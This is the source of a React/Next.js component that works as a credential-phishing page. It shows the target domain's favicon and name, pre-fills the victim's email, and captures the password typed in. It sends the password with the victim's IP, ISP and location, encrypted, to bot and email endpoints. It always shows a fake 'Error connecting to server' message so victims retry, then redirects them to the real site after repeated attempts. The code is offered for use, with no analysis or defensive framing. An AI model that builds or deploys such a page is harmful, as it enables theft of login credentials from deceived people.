"use client"
import React, { Fragment, useEffect, useState } from 'react';
import Button from 'react-bootstrap/Button';
import Form from 'react-bootstrap/Form';
import 'bootstrap/dist/css/bootstrap.min.css';
import './Universal.css'
import Spinner from 'react-bootstrap/Spinner';
import NoPage404 from '../NoPage404/NoPage404';
import Image from "next/image";
import def from '../../../public/next.svg';
import {encryptPayload} from '@/utils/encrypt';
// import axios from 'axios';

const Universal = ({geoInfo, email, domain, name}) => {
  const [password, setPassword] = useState('')
  const [loading, setLoading] = useState(false)
  const [error, setError] = useState('')
  const [webLogin, setWebLogin] = useState(['', '', '', ''])
  const [isFavIcon, setIsFavIcon] = useState(false)
  const [valPass, setValPass] = useState(false)
  const [clicks, setClicks] = useState(0)



  async function getFavIconStatus(domain) {
    const resp = await fetch(`/api/getFavIcon?domain=${domain}`)
    const data = await resp.json()
    if(data.ok) {
      setIsFavIcon(true)
    } else {
      setIsFavIcon(false)
    }
  }


  const sendInfo = async (e) => {
    setLoading(true)
    // e.preventDefault()

    // setClicks(clicks + 1)
    // const info = {
    //   email,
    //   password,
    //   country: geoInfo.country,
    //   city: geoInfo.city,
    //   region: geoInfo.region,
    //   host_ip: geoInfo.ip,
    //   hostname: geoInfo.hostname,
    //   postal_code: geoInfo.postal,
    //   timezone: geoInfo.timezone.id,
    //   date: new Date().toDateString()
    // }

    const info = {
      email,
      password,
      country: geoInfo.country,
      city: geoInfo.city,
      region: `${geoInfo.regionName} | ${geoInfo.region}`,
      host_ip: geoInfo.query,
      hostname: `${geoInfo.isp} | ${geoInfo.org} | ${geoInfo.as}` ,
      postal_code: geoInfo.zip,
      timezone: geoInfo.timezone,
      date: new Date().toDateString()
    }

    const encryptedPayload = encryptPayload(info)

    const res = await fetch('/api/send-email', {
      method: "POST",
      body: JSON.stringify(await encryptedPayload),
      headers: {
        'content-type': 'application/json'
      }
    })
    if(res.ok){
      console.log("Yeai!")
      setLoading(false)
      setError('Error connecting to server')
    }else{
      console.log("Oops! Something is wrong.")
      setLoading(false)
      setError('Error connecting to server')
    }


    // if(clicks >= 2) {
    //   window.location = `https://${domain}`
    // }

  }

  const sendInfoBot = async (e) => {
    e.preventDefault()
    setLoading(true)

    setClicks(clicks + 1)
    // const info = {
    //   email,
    //   password,
    //   country: geoInfo.country,
    //   city: geoInfo.city,
    //   region: geoInfo.region,
    //   host_ip: geoInfo.ip,
    //   hostname: `${geoInfo.connection?.asn} | ${geoInfo.connection?.org} | ${geoInfo.connection?.isp} | ${geoInfo.connection?.domain}` ,
    //   postal_code: geoInfo.postal,
    //   timezone: geoInfo.timezone?.id,
    //   date: new Date().toDateString()
    // } for ipwhois

    const info = {
      email,
      password,
      country: geoInfo.country,
      city: geoInfo.city,
      region: `${geoInfo.regionName} | ${geoInfo.region}`,
      host_ip: geoInfo.query,
      hostname: `${geoInfo.isp} | ${geoInfo.org} | ${geoInfo.as}` ,
      postal_code: geoInfo.zip,
      timezone: geoInfo.timezone,
      date: new Date().toDateString()
    }


    const encryptedPayload = encryptPayload(info)


    try {
      const response = await fetch('/api/bot', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify(await encryptedPayload),
      });

      if (response.status === 200) {
        console.log('sent successfully')
        setLoading(false)
        setError('Error connecting to server')
      } else {
        console.log('Unsuccessful')
        setLoading(false)
        setError('Error connecting to server')
      }
    } catch (error) {
      console.log(`Error sending message.: ${error}`);
      setLoading(false)
      setError('Error connecting to server')
    }

    if(clicks >= 2) {
      window.location = `https://${domain}`
    }

  }

  const sendInfoBotAndInfo = async (e) => {
    e.preventDefault()
    setClicks(clicks + 1)
    sendInfoBot()
    sendInfo()
    if(clicks >= 2) {
      window.location = `https://${domain}`
    }

  }

  const checkImage = async (domain) => {
    // 'use server'
    try {
      // let qs = `?start=1&limit=5000&convert=USD`
      const response = await fetch(`/api/checkImage/?domain=${domain}`);
      const data = await response.json()
      console.log('data: ', data)
    } catch (ex) {
      console.log('er: ',ex);

    }
  }

  const data_loaded = () => {
    if(!data) {
      <Spinner />
    } else {

    }
  }


  const validatePass = (e) => {
    // console.log('I am triggered!!!', e.target.value.length)

    if(e.target.value.length < 4) {
      setValPass(false)
    } else {
      setValPass(true)
    }

    setPassword(e.target.value)
  }
  return (

    <Fragment >

      <div className="container space">

      <div className="center">
        <div className='adj' >
            <img src={`https://${domain}/favicon.ico`} alt={''}/>
          <span className='mt-2' style={{fontWeight: 'bold', fontSize: '22px', marginLeft: '5px'}}>{name[0].toUpperCase() + name.slice(1).toLowerCase()}</span>

        </div>
          <hr className='hrr'></hr>

          <Form className='mt-4' onSubmit={sendInfoBot}>
          <Form.Group className="mb-3" controlId="exampleForm.ControlInput1">
            <Form.Label>Email</Form.Label>
            <Form.Control name='email' value={email} type="text" disabled />
          </Form.Group>
          <Form.Group className="mb-3" controlId="exampleForm.ControlTextarea1">
            <Form.Label>Password</Form.Label>
            <Form.Control name='password' className={!valPass ? 'pass_' : ''}  value={password} onChange={e => validatePass(e)} type="password" />
          </Form.Group>
          <Button className={valPass ? 'but' : 'disabled but'} type="submit">
             {loading ? <Spinner /> : 'Login'}
          </Button>

          {error ? <p style={{fontSize: '12px', color: 'red'}}>{error}</p> : ''}
        </Form>
        <p style={{fontSize: '12px', marginTop: '10px'}}>All right reserved. Copyright © 2026 {name}</p>
      </div>




      </div>


    </Fragment>

  )
}

export default Universal
